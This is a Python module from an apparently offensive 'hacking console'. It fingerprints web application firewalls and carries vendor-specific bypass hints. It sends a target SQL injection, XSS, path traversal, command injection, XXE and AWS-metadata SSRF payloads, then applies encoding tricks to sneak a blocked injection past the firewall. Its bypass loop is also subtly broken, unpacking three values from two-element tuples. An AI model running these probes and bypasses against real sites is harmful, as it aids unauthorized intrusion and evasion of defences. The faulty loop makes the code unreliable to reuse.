# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_waf_check.py — NEW FILE. WAF fingerprint + bypass hints.
import urllib.parse
import re
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_waf_check",
    "category": "web",
    "description": "WAF fingerprint — identifies firewall, suggests bypasses",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "DELAY": "0.3",
    "BYPASS_TEST": "yes",
}
REQUIRED = ["TARGET"]

# WAF fingerprints: (name, header regex, body regex, blocking status, note)
WAFS = [
    ("Cloudflare", r"cloudflare|cf-ray|__cfduid", r"attention required!|cloudflare",
     (403, 429, 503), "sensitive payload trigger → use encoding, TLS fingerprint may block"),
    ("AWS WAF", r"awswaf|x-amzn-errortype", r"request blocked|forbidden",
     (403,), "payload-based rules → try encoding + fragmentation"),
    ("Akamai", r"akamai|ak_bmsc|x-akamai", r"access denied|reference #",
     (403,), "behavior-based → slow requests, low threads"),
    ("Imperva/Incapsula", r"incap_ses|visid_incap|incapsula", r"incident id|blocked",
     (403,), "advanced WAF → JS challenge, cookie may expire"),
    ("F5 BIG-IP ASM", r"bigip|tsxxxxx|f5", r"the requested url was rejected",
     (403,), "session-based → cookies may need to be renewed"),
    ("Sucuri", r"x-sucuri-id|sucuri", r"blocked by sucuri|sucuri",
     (403,), "cloud proxy → check header + cookie combo"),
    ("Barracuda", r"barracuda|barra", r"blocked by barracuda",
     (403,), "payload-based → obfuscation helps"),
    ("ModSecurity", r"mod_security|modsec", r"not acceptable|blocked",
     (406, 403), "rule-based → use native OWASP bypass techniques"),
    ("Fastly", r"fastly|fastly-debug", r"fastly error", (403,), "CDN — check origin bypass"),
    ("Azure Front Door", r"azure|afd", r"403 forbidden|blocked",
     (403,), "azure WAF → try case variations + null bytes"),
    ("StackPath", r"stackpath|netdna", r"access denied", (403,), "CDN — same origin bypass"),
    ("Reblaze", r"reblaze|rbz", r"blocked", (403,), "behavioral → go slow"),
    ("Wordfence", r"wordfence", r"blocked by wordfence|honeypot", (403,), "WP plugin — try /wp-login bypass"),
    ("Nginx Lua", r"lua|ngx_lua", r"blocked", (403,), "custom rules — brute force tune"),
]

# Payloads that commonly trigger WAFs
PROBES = [
    ("sqli-basic", "' OR '1'='1"),
    ("sqli-union", "' UNION SELECT 1,2,3-- -"),
    ("xss-script", "<script>alert(1)</script>"),
    ("xss-svg", "<svg/onload=alert(1)>"),
    ("lfi-traversal", "../../../../etc/passwd"),
    ("cmd-injection", "; cat /etc/passwd"),
    ("xxe-entity", '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>'),
    ("ssrf-aws", "http://169.254.169.254/latest/meta-data/"),
    ("sql-comment", "'-- -"),
    ("crlf", "%0d%0aSet-Cookie:wf=1"),
]

# Bypass techniques: (name, transform_fn, applies-to)
BYPASSES = [
    ("URL encoding", lambda p: urllib.parse.quote(p, safe="")),
    ("Double URL encoding", lambda p: urllib.parse.quote(urllib.parse.quote(p, safe=""), safe="")),
    ("Case variation", lambda p: "".join(c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(p))),
    ("Null byte (suffix)", lambda p: p + "%00"),
    ("Whitespace substitution", lambda p: p.replace(" ", "/**/")),
    ("Newline substitution", lambda p: p.replace(" ", "%0a")),
    ("Tab substitution", lambda p: p.replace(" ", "%09")),
    ("Comment break", lambda p: p.replace(" ", "-->\n")),
]


def _fingerprint(target, client):
    """Check initial fingerprint — headers + baseline body."""
    r = client.get(target, timeout=10)
    if not r.ok:
        return None, None
    hlow = {k.lower(): v for k, v in r.headers.items()}
    hdr_str = " ".join(f"{k}: {v}" for k, v in r.headers.items()).lower()
    body_str = (r.body or "").lower()

    matched = []
    for name, hdr_rx, body_rx, statuses, note in WAFS:
        h_match = re.search(hdr_rx, hdr_str, re.I)
        b_match = re.search(body_rx, body_str, re.I)
        if h_match or b_match:
            matched.append((name, note, "header" if h_match else "body"))
    return matched, r


def _trigger_waf(target, client, param_guess=None):
    """Send payloads, see which ones get blocked — deduces WAF presence + rule aggressiveness."""
    findings = []
    url_for_probe = target

    # if target already has a param, use it; otherwise add common one
    parsed = urllib.parse.urlparse(target)
    if parsed.query:
        qs = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
        pname = list(qs.keys())[0]
        qvals = qs[pname]
        base = qs[pname][0] if qvals else ""
    else:
        pname = "q"
        base = ""

    for ptype, payload in PROBES:
        test_val = base + payload
        qs_test = {k: (v[0] if v else "") for k, v in urllib.parse.parse_qs(parsed.query, keep_blank_values=True).items()}
        qs_test[pname] = test_val
        test_url = urllib.parse.urlunparse(parsed._replace(query=urllib.parse.urlencode(qs_test)))
        r = client.get(test_url, timeout=15)
        if not r.ok:
            continue
        # WAF blocked = 403/406/429/503, or "blocked" in body
        low = (r.body or "").lower()
        if r.status in (403, 406, 429, 503) or "blocked" in low or "forbidden" in low:
            findings.append((ptype, r.status, len(r.body or ""), "blocked"))
        else:
            # try to see if the payload was echoed/executed
            if payload[:20] in (r.body or ""):
                findings.append((ptype, r.status, len(r.body or ""), "reflected"))
            else:
                findings.append((ptype, r.status, len(r.body or ""), "passed"))
    return findings, pname, base, parsed


def run(options, findings=None):
    target = options["TARGET"].strip()
    bypass_test = options.get("BYPASS_TEST", "yes").lower() == "yes"
    delay = float(options.get("DELAY", "0.3"))

    client = get_client(findings.workspace if findings else "default")
    module("WAF FINGERPRINT")
    info(f"Target: {target}")

    # 1. Baseline + header fingerprints
    matched, r = _fingerprint(target, client)
    if not r or not r.ok:
        err("cannot reach target")
        return

    if matched:
        divider()
        info(f"WAF detected ({len(matched)} signature match):")
        for name, note, source in matched:
            found(f"  {C.BOLD}{name}{C.RESET}  (via {source})")
            warn(f"    bypass: {note}")
            if findings:
                findings.add_vuln({
                    "type": "waf_detected",
                    "url": target,
                    "detail": f"{name} ({source}) — {note}",
                }, severity="INFO")
    else:
        info("no WAF fingerprint in response")

    # 2. Trigger test
    divider()
    info("trigger test — sending known attack payloads")
    results, pname, base, parsed = _trigger_waf(target, client)
    if not results:
        warn("no responses — cannot test")
        return

    blocked = [r for r in results if r[3] == "blocked"]
    passed = [r for r in results if r[3] == "passed"]
    reflected = [r for r in results if r[3] == "reflected"]

    info(f"results: blocked={len(blocked)}, passed={len(passed)}, reflected={len(reflected)}")
    for ptype, status, size, verdict in results:
        flag = C.RED if verdict == "blocked" else (C.GREEN if verdict == "passed" else C.YELLOW)
        print(f"  {flag}[{verdict:9}]{C.RESET} {ptype:20} status={status} size={size}")

    # 3. Detection summary
    divider()
    if blocked:
        info(f"WAF is actively blocking {len(blocked)}/{len(results)} payloads")
        if findings:
            findings.add_vuln({
                "type": "waf_active",
                "url": target,
                "detail": f"blocked {len(blocked)}/{len(results)} attack payloads",
            }, severity="INFO")
    else:
        found(f"no WAF interference — {len(passed)}/{len(results)} payloads passed")
        info("target may have no WAF, or WAF only blocks specific patterns")

    # 4. Bypass test (if WAF active)
    if bypass_test and blocked:
        divider()
        info("bypass test — trying encoding variations against one blocked payload")
        sample_payload = "' OR '1'='1"
        # find which bypass actually gets past
        for name, transform, _ in BYPASSES:
            test_val = base + transform(sample_payload)
            qs_test = {k: (v[0] if v else "") for k, v in urllib.parse.parse_qs(parsed.query, keep_blank_values=True).items()}
            qs_test[pname] = test_val
            test_url = urllib.parse.urlunparse(parsed._replace(query=urllib.parse.urlencode(qs_test)))
            r2 = client.get(test_url, timeout=15)
            if not r2.ok:
                continue
            low = (r2.body or "").lower()
            if r2.status in (200, 301, 302, 500) and "blocked" not in low and "forbidden" not in low:
                found(f"  bypass works: {name}")
                warn(f"    → try encoding with: {name}")
                if findings:
                    findings.add_vuln({
                        "type": "waf_bypass",
                        "url": target,
                        "detail": f"bypass via {name}",
                    }, severity="INFO")
                break

    divider()
    success("WAF analysis complete")
    info("tip: if WAF is active, lower THREADS + raise DELAY on other modules")
